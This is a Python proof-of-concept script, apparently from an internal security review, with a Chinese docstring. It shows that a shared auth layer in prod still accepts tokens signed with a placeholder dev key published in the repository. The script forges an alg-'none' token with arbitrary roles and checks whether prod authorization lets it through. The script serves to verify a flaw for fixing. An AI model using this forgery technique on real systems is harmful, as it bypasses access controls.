"""豆包独立复核 · 复现脚本：共享鉴权层在 prod 环境仍接受 DEV 占位密钥签发的令牌。

用法：
  python _collab/doubao/probe_shared_auth.py
预期（当前代码）：
  verified actor_type = USER roles = ['INTEGRATION']
  authorize in prod -> (True, 'OK')
  forged(alg none + dev key) -> ('forged', ['QA', 'INTEGRATION']) | prod authorize WRITE? (True, 'OK')
即：MFG_ENV=prod 时，用仓库内公开的占位密钥即可伪造任意角色令牌，authorize 仍放行。
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "shared"))

from mfg_common.auth import (  # noqa: E402
    DEV_SIGNING_KEY,
    Principal,
    authorize,
    issue_dev_token,
    verify_dev_token,
)


def b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def main() -> int:
    p = Principal("attacker", ["INTEGRATION"], actor_type="SERVICE_DEV")
    pr = verify_dev_token(issue_dev_token(p))
    print("verified actor_type =", pr.actor_type, "roles =", pr.roles)
    print("authorize in prod ->", authorize(pr, "INGEST_EVENT", environment="prod"))

    h = b64(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    pay = b64(json.dumps({"sub": "forged", "roles": ["QA", "INTEGRATION"],
                          "exp": int(time.time()) + 99999}).encode())
    sig = b64(hmac.new(DEV_SIGNING_KEY.encode(), f"{h}.{pay}".encode(), hashlib.sha256).digest())
    pr2 = verify_dev_token(f"{h}.{pay}.{sig}")
    print("forged(alg none + dev key) ->", pr2 and (pr2.sub, pr2.roles),
          "| prod authorize WRITE? ", authorize(pr2, "INGEST_EVENT", environment="prod"))
    ok = authorize(pr2, "INGEST_EVENT", environment="prod")[0]
    print("RESULT:", "VULNERABLE（prod 仍放行 DEV 占位令牌）" if ok else "FIXED")
    return 0 if ok else 0


if __name__ == "__main__":
    raise SystemExit(main())